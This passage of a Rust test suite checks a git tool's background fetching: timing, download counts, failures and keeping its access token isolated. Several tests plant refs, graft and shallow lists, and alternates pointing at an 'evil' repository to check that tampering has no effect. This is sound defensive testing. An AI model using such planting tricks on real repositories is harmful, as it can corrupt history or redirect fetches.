            git(&src, &["checkout", "-q", "main"]);
            t.round().await;
            restart(&mut t);
            t.remote.push("main", &[("A.md", "a\n")]);
            t.clock.advance(LONG_AGO);
            count_downloads(&t);

            t.round().await;

            assert_eq!(downloaded(&t), 3);
            let clone = t.setup.clone_of(t.remote.project);
            for (landed, pushed) in [
                ("refs/remotes/origin/main", "refs/heads/main"),
                ("refs/remotes/origin/feature", "refs/heads/feature"),
                ("refs/tags/v1", "refs/tags/v1"),
            ] {
                assert_eq!(
                    git(&clone, &["rev-parse", landed]).trim(),
                    t.setup.remote_at(&t.remote, pushed)
                );
            }
            assert_eq!(
                git(&clone, &["cat-file", "-t", "refs/tags/v1"]).trim(),
                "tag"
            );
            assert_eq!(
                git(
                    &clone,
                    &["rev-list", "--count", "origin/main..origin/feature"]
                )
                .trim(),
                "3"
            );
        }

        #[tokio::test]
        async fn a_round_after_one_stopped_by_the_time_limit_downloads_only_what_the_clone_lacks() {
            let mut t = cloned().await;
            t.round().await;
            t.remote.push("main", &[("A.md", "a\n")]);
            t.clock.advance(LONG_AGO);
            let was = t.origin("main");
            let release = t.hold_downloads(":");
            limit_git_to(&mut t, Duration::from_secs(4)).await;
            let logs = Logged::default();
            let guard = logs.capture();
            t.round().await;
            drop(guard);
            assert!(
                logs.text().contains("did not finish within 4 s"),
                "{}",
                logs.text()
            );
            assert_eq!(t.origin("main"), was);
            limit_git_to(&mut t, GIT_WITHIN).await;
            std::fs::write(&release, "").unwrap();
            t.clock.advance(LONG_AGO);
            count_downloads(&t);

            t.round().await;

            assert_eq!(downloaded(&t), 3);
            assert_eq!(t.origin("main"), t.setup.remote_at(&t.remote, "main"));
        }

        #[tokio::test]
        async fn a_round_whose_kept_objects_were_dropped_downloads_only_what_the_clone_lacks() {
            let t = cloned().await;
            t.round().await;
            std::os::unix::fs::symlink("/dev/null", kept_objects(&t).join("pack/planted.pack"))
                .unwrap();
            t.remote.push("main", &[("A.md", "a\n")]);
            t.clock.advance(LONG_AGO);
            count_downloads(&t);

            t.round().await;

            assert_eq!(downloaded(&t), 3);
        }

        #[tokio::test]
        async fn the_clone_is_read_without_the_token_and_only_by_a_round_with_nothing_kept() {
            let t = cloned().await;
            let configs = t.setup.data.path().join("configs");
            t.wrap(&format!(
                "case \"$(pwd -P)\" in */fetches/*) cat config >> '{}';; esac",
                configs.display()
            ));

            let mark = t.mark();
            t.round().await;
            let first = lent(&t, mark);
            let mark = t.mark();
            t.clock.advance(LONG_AGO);
            t.round().await;

            let clone = t.setup.clone_of(t.remote.project);
            assert_eq!(first.len(), 1, "{first:#?}");
            let (token, _, args) = &first[0];
            assert!(!token, "{args}");
            assert!(args.contains(&*clone.to_string_lossy()), "{args}");
            assert_eq!(lent(&t, mark), Vec::new());
            let configs = std::fs::read_to_string(&configs).unwrap()
                + &std::fs::read_to_string(clone.join("config")).unwrap();
            assert!(configs.contains("bare = true"), "{configs}");
            assert!(!configs.contains(TOKEN), "{configs}");
        }

        #[tokio::test]
        async fn a_ref_planted_in_the_clone_is_neither_kept_nor_moved() {
            let t = cloned().await;
            let clone = t.setup.clone_of(t.remote.project);
            let mine = git(
                &clone,
                &[
                    "-c",
                    "user.name=t",
                    "-c",
                    "user.email=t@example.invalid",
                    "commit-tree",
                    "-m",
                    "planted",
                    &format!("{}^{{tree}}", t.origin("main")),
                ],
            );
            git(
                &clone,
                &["update-ref", "refs/remotes/origin/planted", mine.trim()],
            );

            t.round().await;

            assert_eq!(kept_refs(&t), ["refs/remotes/origin/main"]);
            assert_eq!(t.origin("planted"), mine.trim());
        }

        #[tokio::test]
        async fn a_clone_that_cannot_lend_its_objects_leaves_the_round_to_download_all() {
            let t = cloned().await;
            t.remote.push("main", &[("A.md", "a\n")]);
            t.wrap(
                "case \"$(pwd -P)\" in */fetches/*) case \" $* \" in *\"+refs/heads/\"*) ;; \
                 *\" fetch \"*) echo 'fatal: broken clone' >&2; exit 128;; esac;; esac",
            );
            count_downloads(&t);
            let logs = Logged::default();
            let _guard = logs.capture();

            t.round().await;

            let all = git(&t.remote.bare, &["rev-list", "--objects", "--all"]);
            assert_eq!(downloaded(&t), all.lines().count() as u64);
            assert_eq!(t.origin("main"), t.setup.remote_at(&t.remote, "main"));
            assert!(logs.text().contains("broken clone"), "{}", logs.text());
            assert!(!logs.text().contains("background fetch failed"));
        }

        async fn a_history_cut_in_the_clone_stays_whole_in_the_round(planted: &str) {
            let t = cloned().await;
            let data = t.setup.data.path();
            let list = t.setup.clone_of(t.remote.project).join(planted);
            std::fs::create_dir_all(list.parent().unwrap()).unwrap();
            std::fs::write(&list, format!("{}\n", t.origin("main"))).unwrap();
            t.remote.push("main", &[("A.md", "a\n")]);
            let shallow = data.join("staged-shallow");
            t.wrap(&format!(
                "case \"$(pwd -P)\" in */fetches/*) [ ! -e shallow ] || touch '{}';; esac",
                shallow.display()
            ));

            let mark = t.mark();
            t.round().await;

            assert_eq!(lent(&t, mark).len(), 1);
            assert!(!shallow.exists());
            let tip = t.setup.remote_at(&t.remote, "main");
            assert_eq!(t.origin("main"), tip);
            git(data, &["init", "-q", "--bare", "check.git"]);
            let check = data.join("check.git");
            std::fs::write(
                check.join("objects/info/alternates"),
                format!("{}\n", kept_objects(&t).display()),
            )
            .unwrap();
            let history = ["rev-list", "--objects", tip.as_str()];
            assert_eq!(git(&check, &history), git(&t.remote.bare, &history));
        }

        #[tokio::test]
        async fn a_shallow_list_planted_in_the_clone_cuts_no_history_of_the_round() {
            a_history_cut_in_the_clone_stays_whole_in_the_round("shallow").await;
        }

        #[tokio::test]
        async fn a_graft_list_planted_in_the_clone_cuts_no_history_of_the_round() {
            a_history_cut_in_the_clone_stays_whole_in_the_round("info/grafts").await;
        }

        #[tokio::test]
        async fn a_remote_that_stays_unreachable_costs_one_copy_of_the_clone() {
            let t = cloned().await;
            t.wrap(
                "case \"$(pwd -P)\" in */fetches/*) case \" $* \" in \
                 *\"+refs/heads/\"*|*\" ls-remote \"*) echo 'fatal: unreachable' >&2; exit 128;; \
                 esac;; esac",
            );

            let mark = t.mark();
            t.round().await;
            t.round().await;
            t.round().await;

            let copies = lent(&t, mark);
            assert_eq!(copies.len(), 1, "{copies:#?}");
        }

        #[tokio::test]
        async fn a_clone_with_no_refs_is_not_asked_for_its_objects() {
            let t = cloned().await;
            let clone = t.setup.clone_of(t.remote.project);
            for reference in t
                .setup
                .workspaces
                .inner
                .tracked(&clone)
                .await
                .unwrap()
                .keys()
            {
                git(&clone, &["update-ref", "-d", reference]);
            }

            let mark = t.mark();
            t.round().await;

            assert_eq!(lent(&t, mark), Vec::new());
            assert_eq!(t.origin("main"), t.setup.remote_at(&t.remote, "main"));
        }

        fn failing(t: &Ahead) -> bool {
            lock(&t.setup.workspaces.inner.failing).contains(&t.remote.project)
        }

        #[tokio::test]
        async fn a_round_after_a_failed_one_asks_the_remote_with_the_token_before_it_borrows() {
            let t = cloned().await;
            let down = t.setup.data.path().join("down");
            t.wrap(&format!(
                "case \"$(pwd -P)\" in */fetches/*) case \" $* \" in *\" ls-remote \"*|*\"+refs/heads/\"*) \
                 [ -n \"$FOUNDRY_GIT_TOKEN\" ] && [ ! -e '{}' ] || {{ echo 'fatal: refused' >&2; exit 128; }};; \
                 esac;; esac",
                down.display()
            ));
            std::fs::write(&down, "").unwrap();
            t.round().await;
            assert!(failing(&t));
            std::fs::remove_file(&down).unwrap();
            t.remote.push("main", &[("A.md", "a\n")]);
            t.clock.advance(LONG_AGO);

            let mark = t.mark();
            t.round().await;

            let calls: Vec<(bool, String)> = t
                .setup
                .git_calls()
                .into_iter()
                .skip(mark)
                .filter(|(_, dir, ..)| dir.to_string_lossy().contains("/fetches/"))
                .map(|(token, _, args, ..)| (token, args))
                .collect();
            let named = |args: &str, command: &str| args.split_whitespace().any(|a| a == command);
            let asked = calls
                .iter()
                .position(|(_, args)| named(args, "ls-remote"))
                .unwrap_or_else(|| panic!("the remote was never asked: {calls:#?}"));
            let borrowed = calls
                .iter()
                .position(|(_, args)| named(args, "fetch") && !args.contains("+refs/heads/"))
                .unwrap_or_else(|| panic!("the clone never lent: {calls:#?}"));
            assert!(asked < borrowed, "{calls:#?}");
            assert!(calls[asked].0, "{calls:#?}");
            assert_eq!(t.origin("main"), t.setup.remote_at(&t.remote, "main"));
        }

        #[tokio::test]
        async fn a_round_whose_landing_failed_leaves_its_download_to_the_next() {
            let t = cloned().await;
            t.remote.push("main", &[("A.md", "a\n")]);
            let clone = t.setup.clone_of(t.remote.project);
            let held = clone.join("refs/remotes/origin/main.lock");
            std::fs::create_dir_all(held.parent().unwrap()).unwrap();
            std::fs::write(&held, "").unwrap();
            t.round().await;
            std::fs::remove_file(&held).unwrap();
            assert!(failing(&t));
            t.remote.push("main", &[("B.md", "b\n")]);
            t.clock.advance(LONG_AGO);
            count_downloads(&t);

            let mark = t.mark();
            t.round().await;

            assert_eq!(lent(&t, mark), Vec::new());
            assert_eq!(downloaded(&t), 3);
            assert_eq!(t.origin("main"), t.setup.remote_at(&t.remote, "main"));
            assert!(!failing(&t));
        }
    }

    #[tokio::test]
    async fn a_manual_create_within_two_minutes_of_a_background_fetch_runs_no_fetch() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.clock.advance(LONG_AGO);
        t.remote.push("main", &[("A.md", "a\n")]);
        t.round().await;
        let fetched = t.setup.remote_at(&t.remote, "main");
        t.remote.push("main", &[("B.md", "b\n")]);
        t.clock.advance(FRESH);

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "main", "second").await;

        assert_eq!(t.calls_since(mark, "fetch"), Vec::new());
        assert_eq!(t.calls_since(mark, "ls-remote"), Vec::new());
        assert_eq!(t.head(id).await, fetched);
    }

    #[tokio::test]
    async fn a_manual_create_more_than_two_minutes_after_the_last_fetch_fetches_first() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.clock.advance(LONG_AGO);
        t.remote.push("main", &[("A.md", "a\n")]);
        t.round().await;
        t.remote.push("main", &[("B.md", "b\n")]);
        let latest = t.setup.remote_at(&t.remote, "main");
        t.clock.advance(STALE);

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "main", "second").await;

        assert!(!t.calls_since(mark, "fetch").is_empty());
        assert_eq!(t.head(id).await, latest);
    }

    #[tokio::test]
    async fn a_create_fetch_counts_as_the_last_fetch() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        let fetched = t.setup.remote_at(&t.remote, "main");
        t.remote.push("main", &[("A.md", "a\n")]);
        t.clock.advance(FRESH);

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "main", "second").await;

        assert_eq!(t.calls_since(mark, "fetch"), Vec::new());
        assert_eq!(t.head(id).await, fetched);
    }

    #[tokio::test]
    async fn a_base_pushed_after_the_last_fetch_is_fetched_and_the_create_succeeds() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.clock.advance(LONG_AGO);
        t.round().await;
        t.remote.push("late", &[("LATE.md", "late\n")]);
        let late = t.setup.remote_at(&t.remote, "late");
        t.clock.advance(Duration::from_secs(1));

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "late", "on-late").await;

        assert!(!t.calls_since(mark, "fetch").is_empty());
        assert_eq!(t.head(id).await, late);
    }

    #[tokio::test]
    async fn a_branch_checkout_not_among_the_fetched_refs_is_fetched_first() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.clock.advance(LONG_AGO);
        t.round().await;
        t.remote.push("pushed-late", &[("LATE.md", "late\n")]);
        let late = t.setup.remote_at(&t.remote, "pushed-late");

        let mark = t.mark();
        let checkout = Checkout::Branch {
            name: "pushed-late".into(),
        };
        let id = t
            .setup
            .make(&t.remote, "on-branch", checkout, Provision::None, None)
            .await
            .unwrap();

        assert!(!t.calls_since(mark, "fetch").is_empty());
        assert_eq!(t.head(id).await, late);
    }

    #[tokio::test]
    async fn a_factory_create_fetches_even_right_after_a_background_fetch() {
        let t = Ahead::with(Some(secrets_with_token()));
        t.setup.factory_on(t.remote.project, "rawphp");
        t.setup
            .make(
                &t.remote,
                "first",
                Checkout::NewBranch {
                    base: "main".into(),
                    branch: None,
                },
                Provision::None,
                tag(t.remote.project, "run-1"),
            )
            .await
            .unwrap();
        t.clock.advance(LONG_AGO);
        t.round().await;
        t.remote.push("main", &[("A.md", "a\n")]);
        let latest = t.setup.remote_at(&t.remote, "main");

        let mark = t.mark();
        let manual = t.setup.create(&t.remote, "main", "manual").await;
        assert_eq!(t.calls_since(mark, "fetch"), Vec::new());
        assert_ne!(t.head(manual).await, latest);

        let mark = t.mark();
        let id = t
            .setup
            .make(
                &t.remote,
                "second",
                Checkout::NewBranch {
                    base: "main".into(),
                    branch: None,
                },
                Provision::None,
                tag(t.remote.project, "run-2"),
            )
            .await
            .unwrap();

        let fetches = t.calls_since(mark, "fetch");
        assert!(fetches.iter().any(|(token, _, _)| *token), "{fetches:#?}");
        assert_eq!(t.head(id).await, latest);
    }

    #[tokio::test]
    async fn a_manual_create_does_not_wait_for_a_background_fetch_that_hangs() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.clock.advance(LONG_AGO);
        let blocked = t.setup.data.path().join("blocked");
        let release = t.hold_downloads(&format!("touch '{}'", blocked.display()));
        let tasks = t.setup.workspaces.inner.fetch_ahead_round().await;
        let deadline = Instant::now() + WAIT;
        while !blocked.exists() {
            assert!(Instant::now() < deadline, "the background fetch never ran");
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        t.remote.push("main", &[("A.md", "a\n")]);
        let latest = t.setup.remote_at(&t.remote, "main");

        let made = tokio::time::timeout(
            Duration::from_secs(10),
            t.setup
                .workspaces
                .create(t.remote.project, "main", "second"),
        )
        .await;

        std::fs::write(&release, "").unwrap();
        for task in tasks {
            task.await.unwrap();
        }
        let id = made
            .expect("the create waited for the background fetch")
            .unwrap();
        assert_eq!(t.head(id).await, latest);
    }

    #[tokio::test]
    async fn a_background_round_runs_no_more_than_its_bound_of_fetches_at_once() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        for n in 0..FETCH_AHEAD_AT_ONCE + 2 {
            let remote = t.setup.project(&[("README.md", "hello\n")]);
            t.setup.create(&remote, "main", &format!("more-{n}")).await;
        }
        let started = t.setup.data.path().join("started");
        std::fs::create_dir_all(&started).unwrap();
        let release = t.hold_downloads(&format!(
            "mktemp '{}/f.XXXXXX' >/dev/null",
            started.display()
        ));
        let running = || std::fs::read_dir(&started).unwrap().count();

        let tasks = t.setup.workspaces.inner.fetch_ahead_round().await;
        let deadline = Instant::now() + WAIT;
        while running() < FETCH_AHEAD_AT_ONCE {
            assert!(
                Instant::now() < deadline,
                "the background fetches never ran"
            );
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        tokio::time::sleep(Duration::from_millis(500)).await;
        let at_once = running();

        std::fs::write(&release, "").unwrap();
        for task in tasks {
            task.await.unwrap();
        }
        assert_eq!(at_once, FETCH_AHEAD_AT_ONCE);
        assert_eq!(running(), FETCH_AHEAD_AT_ONCE + 3);
    }

    #[tokio::test]
    async fn a_round_whose_landing_fails_records_no_fetch_and_moves_no_ref() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        let before = t.setup.remote_at(&t.remote, "main");
        t.remote.push("main", &[("A.md", "a\n")]);
        let latest = t.setup.remote_at(&t.remote, "main");
        t.clock.advance(LONG_AGO);
        let clone = t.setup.clone_of(t.remote.project);
        let held = clone.join("refs/remotes/origin/main.lock");
        std::fs::create_dir_all(held.parent().unwrap()).unwrap();
        std::fs::write(&held, "").unwrap();
        let logs = Logged::default();
        let _guard = logs.capture();

        t.round().await;
        std::fs::remove_file(&held).unwrap();

        let failed = logs.text().matches("background fetch failed").count();
        assert_eq!(failed, 1, "{}", logs.text());
        assert_eq!(
            git(&clone, &["rev-parse", "refs/remotes/origin/main"]).trim(),
            before
        );
        let mark = t.mark();
        let id = t.setup.create(&t.remote, "main", "after-landing").await;
        assert!(!t.calls_since(mark, "fetch").is_empty());
        assert_eq!(t.head(id).await, latest);
    }

    #[tokio::test]
    async fn a_repo_move_drops_the_default_branch_the_old_repo_named() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        default_trunk(&t.remote);
        t.clock.advance(LONG_AGO);
        t.round().await;
        let moved = t.setup.project(&[("README.md", "moved\n")]);
        move_repo(&t.setup, t.remote.project, &moved.bare.to_string_lossy());
        t.setup.create(&t.remote, "main", "after-move").await;

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "", "empty").await;

        assert!(!t.calls_since(mark, "ls-remote").is_empty());
        assert_eq!(t.setup.body(id).base, "main");
    }

    #[tokio::test]
    async fn a_round_removes_the_kept_objects_of_a_project_it_no_longer_fetches() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        let other = t.setup.project(&[("README.md", "other\n")]);
        t.setup.create(&other, "main", "other").await;
        t.round().await;
        let kept = |remote: &Remote| {
            t.setup
                .data
                .path()
                .join("fetches")
                .join(format!("{}-ahead.objects", remote.project))
        };
        assert!(kept(&t.remote).is_dir());
        assert!(kept(&other).is_dir());
        {
            let mut store = t.setup.store.lock().unwrap();
            let mut settings = store.settings().unwrap();
            settings.seq += 1;
            settings.projects.retain(|p| p.id != t.remote.project);
            assert!(store.apply_settings(settings).unwrap());
        }

        t.round().await;

        assert!(!kept(&t.remote).exists());
        assert!(kept(&other).is_dir());
    }

    #[tokio::test]
    async fn a_base_ref_moved_in_the_clone_since_the_last_fetch_makes_the_create_fetch() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        let before = t.setup.remote_at(&t.remote, "main");
        t.remote.push("main", &[("A.md", "a\n")]);
        let latest = t.setup.remote_at(&t.remote, "main");
        t.clock.advance(LONG_AGO);
        t.round().await;
        let clone = t.setup.clone_of(t.remote.project);
        git(&clone, &["update-ref", "refs/remotes/origin/main", &before]);
        t.clock.advance(FRESH);

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "main", "after-move").await;

        assert!(!t.calls_since(mark, "fetch").is_empty());
        assert_eq!(t.head(id).await, latest);
    }

    #[tokio::test]
    async fn a_base_ref_moved_in_the_clone_while_the_round_downloads_makes_the_create_fetch() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        let before = t.setup.remote_at(&t.remote, "main");
        t.remote.push("main", &[("A.md", "a\n")]);
        let latest = t.setup.remote_at(&t.remote, "main");
        let clone = t.setup.clone_of(t.remote.project);
        let release = t.hold_downloads(&format!(
            "(unset GIT_DIR GIT_COMMON_DIR; planted=$(git -c 'user.name=Foundry Test' -c user.email=test@foundry.invalid \
             -c commit.gpgsign=false --git-dir='{0}' commit-tree '{1}^{{tree}}' -p '{1}' -m planted) && \
             git --git-dir='{0}' update-ref refs/remotes/origin/main \"$planted\")",
            clone.display(),
            before
        ));
        std::fs::write(&release, "").unwrap();
        t.clock.advance(LONG_AGO);
        t.round().await;
        let planted = git(&clone, &["rev-parse", "refs/remotes/origin/main"]);
        assert_ne!(planted.trim(), before);
        assert_ne!(planted.trim(), latest);
        t.clock.advance(FRESH);

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "main", "after-plant").await;

        assert!(!t.calls_since(mark, "fetch").is_empty());
        assert_eq!(t.head(id).await, latest);
    }

    #[tokio::test]
    async fn a_background_fetch_still_running_is_not_started_again() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        let blocked = t.setup.data.path().join("blocked");
        let release = t.hold_downloads(&format!("touch '{}'", blocked.display()));
        let first = t.setup.workspaces.inner.fetch_ahead_round().await;
        assert_eq!(first.len(), 1);
        let deadline = Instant::now() + WAIT;
        while !blocked.exists() {
            assert!(Instant::now() < deadline, "the background fetch never ran");
            tokio::time::sleep(Duration::from_millis(20)).await;
        }

        let second = t.setup.workspaces.inner.fetch_ahead_round().await;

        std::fs::write(&release, "").unwrap();
        for task in first.into_iter().chain(second.into_iter()) {
            task.await.unwrap();
        }
        let fetches: Vec<_> = t
            .calls_since(0, "fetch")
            .into_iter()
            .filter(|(_, dir, args)| {
                dir.to_string_lossy().contains("/fetches/") && args.contains("+refs/heads/")
            })
            .collect();
        assert_eq!(fetches.len(), 1, "{fetches:#?}");
    }

    #[tokio::test]
    async fn an_empty_base_within_two_minutes_uses_the_default_branch_the_background_fetch_read() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        default_trunk(&t.remote);
        t.clock.advance(LONG_AGO);
        t.round().await;
        t.clock.advance(FRESH);

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "", "empty").await;

        assert_eq!(t.calls_since(mark, "ls-remote"), Vec::new());
        assert_eq!(t.calls_since(mark, "fetch"), Vec::new());
        assert_eq!(t.setup.body(id).base, "trunk");
        assert_eq!(t.head(id).await, t.setup.remote_at(&t.remote, "trunk"));
    }

    #[tokio::test]
    async fn an_empty_base_more_than_two_minutes_after_the_background_fetch_asks_the_remote() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.clock.advance(LONG_AGO);
        t.round().await;
        default_trunk(&t.remote);
        t.clock.advance(STALE);

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "", "empty").await;

        assert!(!t.calls_since(mark, "ls-remote").is_empty());
        assert_eq!(t.setup.body(id).base, "trunk");
    }

    #[tokio::test]
    async fn the_background_fetch_records_the_remotes_default_branch_in_the_clone() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        default_trunk(&t.remote);

        t.round().await;

        let clone = t.setup.clone_of(t.remote.project);
        assert_eq!(
            git(&clone, &["symbolic-ref", "refs/remotes/origin/HEAD"]).trim(),
            "refs/remotes/origin/trunk"
        );
        assert_eq!(
            git(&clone, &["rev-parse", "refs/remotes/origin/trunk"]).trim(),
            t.setup.remote_at(&t.remote, "trunk")
        );
        assert_eq!(t.ahead_repos(), Vec::<String>::new());
    }

    #[tokio::test]
    async fn a_failing_background_fetch_is_logged_once_until_one_succeeds_and_changes_nothing() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        let before = t.setup.remote_at(&t.remote, "main");
        t.remote.push("main", &[("A.md", "a\n")]);
        t.clock.advance(LONG_AGO);
        let broken = t.setup.data.path().join("broken");
        std::fs::write(&broken, "").unwrap();
        t.wrap(&format!(
            "case \"$(pwd -P)\" in */fetches/*) if [ -e '{}' ]; then \
             echo 'fatal: unreachable' >&2; exit 128; fi;; esac",
            broken.display()
        ));
        let logs = Logged::default();
        let _guard = logs.capture();

        t.round().await;
        t.round().await;
        let failed = |logs: &Logged| logs.text().matches("background fetch failed").count();
        assert_eq!(failed(&logs), 1, "{}", logs.text());
        let clone = t.setup.clone_of(t.remote.project);
        assert_eq!(
            git(&clone, &["rev-parse", "refs/remotes/origin/main"]).trim(),
            before
        );
        assert_eq!(t.ahead_repos(), Vec::<String>::new());

        let mark = t.mark();
        t.setup.create(&t.remote, "main", "after-failure").await;
        assert!(!t.calls_since(mark, "fetch").is_empty());

        std::fs::remove_file(&broken).unwrap();
        t.round().await;
        std::fs::write(&broken, "").unwrap();
        t.round().await;
        assert_eq!(failed(&logs), 2, "{}", logs.text());
    }

    #[tokio::test]
    async fn the_background_fetch_of_a_factory_project_holds_the_token_only_in_its_fetch_repo() {
        let t = Ahead::with(Some(secrets_with_token()));
        t.setup.factory_on(t.remote.project, "rawphp");
        t.setup.create(&t.remote, "main", "first").await;
        t.remote.push("main", &[("A.md", "a\n")]);
        let latest = t.setup.remote_at(&t.remote, "main");
        t.clock.advance(LONG_AGO);

        let mark = t.mark();
        t.round().await;

        let calls: Vec<_> = t.setup.git_calls().into_iter().skip(mark).collect();
        assert!(calls.iter().any(|(token, ..)| *token), "{calls:#?}");
        for (token, dir, args, _, _) in &calls {
            if *token {
                assert!(
                    dir.to_string_lossy().contains("/fetches/"),
                    "{dir:?} {args}"
                );
            }
        }
        let clone = t.setup.clone_of(t.remote.project);
        assert_eq!(
            git(&clone, &["rev-parse", "refs/remotes/origin/main"]).trim(),
            latest
        );
        assert_eq!(t.ahead_repos(), Vec::<String>::new());
    }

    #[tokio::test]
    async fn a_repo_moved_since_the_background_fetch_is_fetched_by_the_create() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.clock.advance(LONG_AGO);
        t.round().await;
        let moved = t.setup.project(&[("MOVED.md", "moved\n")]);
        move_repo(&t.setup, t.remote.project, &moved.bare.to_string_lossy());

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "main", "after-move").await;

        assert!(!t.calls_since(mark, "fetch").is_empty());
        assert_eq!(t.head(id).await, t.setup.remote_at(&moved, "main"));
    }

    #[tokio::test]
    async fn a_clone_still_on_the_repo_it_was_moved_from_is_not_fetched_in_the_background() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        let moved = t.setup.project(&[("MOVED.md", "moved\n")]);
        move_repo(&t.setup, t.remote.project, &moved.bare.to_string_lossy());

        let mark = t.mark();
        t.round().await;

        let staged: Vec<_> = t
            .setup
            .git_calls()
            .into_iter()
            .skip(mark)
            .filter(|(_, dir, ..)| dir.to_string_lossy().contains("/fetches/"))
            .collect();
        assert!(staged.is_empty(), "{staged:#?}");
    }

    #[tokio::test]
    async fn a_clone_of_a_project_no_longer_in_settings_is_not_fetched() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        {
            let mut store = t.setup.store.lock().unwrap();
            let mut settings = store.settings().unwrap();
            settings.seq += 1;
            settings.projects.retain(|p| p.id != t.remote.project);
            assert!(store.apply_settings(settings).unwrap());
        }

        let tasks = t.setup.workspaces.inner.fetch_ahead_round().await;

        assert!(tasks.is_empty());
    }

    #[tokio::test]
    async fn a_branch_checkout_fetches_first_even_right_after_a_background_fetch() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.remote.push("feature", &[("F.md", "one\n")]);
        t.clock.advance(LONG_AGO);
        t.round().await;
        t.remote.push("feature", &[("F.md", "two\n")]);
        let latest = t.setup.remote_at(&t.remote, "feature");
        t.clock.advance(Duration::from_secs(1));

        let mark = t.mark();
        let id = t
            .setup
            .make(
                &t.remote,
                "on-feature",
                existing("feature"),
                Provision::None,
                None,
            )
            .await
            .unwrap();

        assert!(!t.calls_since(mark, "fetch").is_empty());
        assert_eq!(t.head(id).await, latest);
    }

    #[tokio::test]
    async fn a_commit_pushed_after_the_last_fetch_is_fetched_and_checked_out() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.clock.advance(LONG_AGO);
        t.round().await;
        t.remote.push("main", &[("C.md", "c\n")]);
        let sha = t.setup.remote_at(&t.remote, "main");
        t.clock.advance(Duration::from_secs(1));

        let id = t
            .setup
            .make(
                &t.remote,
                "on-commit",
                commit_of(&sha),
                Provision::None,
                None,
            )
            .await
            .unwrap();

        assert_eq!(t.head(id).await, sha);
    }

    #[tokio::test]
    async fn the_background_fetch_of_a_factory_project_downloads_only_what_its_last_round_lacked() {
        let t = Ahead::with(Some(secrets_with_token()));
        t.setup.factory_on(t.remote.project, "rawphp");
        t.setup.create(&t.remote, "main", "first").await;
        t.clock.advance(LONG_AGO);
        t.round().await;
        t.remote.push("main", &[("A.md", "a\n")]);
        let (before, after) = (
            t.setup.data.path().join("before"),
            t.setup.data.path().join("after"),
        );
        t.wrap(&format!(
            "case \"$(pwd -P)\" in */fetches/*) case \" $* \" in *\" ls-remote \"*) \
             git count-objects -v > '{}';; *\" fetch \"*) git count-objects -v > '{}';; esac;; esac",
            after.display(),
            before.display()
        ));
        t.clock.advance(LONG_AGO);

        t.round().await;

        let count = |file: &Path| -> u64 {
            let counts = std::fs::read_to_string(file).unwrap();
            ["count:", "in-pack:"]
                .iter()
                .map(|key| {
                    counts
                        .lines()
                        .find_map(|line| line.strip_prefix(key))
                        .unwrap()
                        .trim()
                        .parse::<u64>()
                        .unwrap()
                })
                .sum()
        };
        assert_eq!(count(&after) - count(&before), 3);
        assert_eq!(t.origin("main"), t.setup.remote_at(&t.remote, "main"));
    }

    #[tokio::test]
    async fn the_token_holding_background_fetch_reads_no_objects_or_refs_of_the_clone() {
        let t = Ahead::with(Some(secrets_with_token()));
        t.setup.factory_on(t.remote.project, "rawphp");
        t.setup.create(&t.remote, "main", "first").await;
        let clone = t.setup.clone_of(t.remote.project);
        let other = other_repo(&t.setup, "evil\n");
        std::fs::write(
            clone.join("objects/info/alternates"),
            format!("{}\n", other.join("objects").display()),
        )
        .unwrap();
        git(
            &clone,
            &[
                "update-ref",
                "refs/remotes/origin/planted",
                &t.origin("main"),
            ],
        );
        let seen = t.setup.data.path().join("seen");
        t.wrap(&format!(
            "if [ -n \"$FOUNDRY_GIT_TOKEN\" ]; then {{ cat \"$GIT_DIR/objects/info/alternates\" \
             2>/dev/null; git for-each-ref --format='%(refname)'; }} >> '{}'; fi",
            seen.display()
        ));
        t.clock.advance(LONG_AGO);
        t.round().await;
        let kept = t
            .setup
            .data
            .path()
            .join("fetches")
            .join(format!("{}-ahead.objects", t.remote.project));
        std::fs::create_dir_all(kept.join("info")).unwrap();
        std::fs::write(
            kept.join("info/alternates"),
            format!("{}\n", clone.join("objects").display()),
        )
        .unwrap();
        t.remote.push("main", &[("A.md", "a\n")]);
        t.clock.advance(LONG_AGO);

        t.round().await;

        let seen = std::fs::read_to_string(&seen).unwrap();
        assert!(seen.contains("refs/remotes/origin/main"), "{seen}");
        assert!(!seen.contains("objects"), "{seen}");
        assert!(!seen.contains("planted"), "{seen}");
        assert_eq!(t.origin("main"), t.setup.remote_at(&t.remote, "main"));
    }

    #[tokio::test]
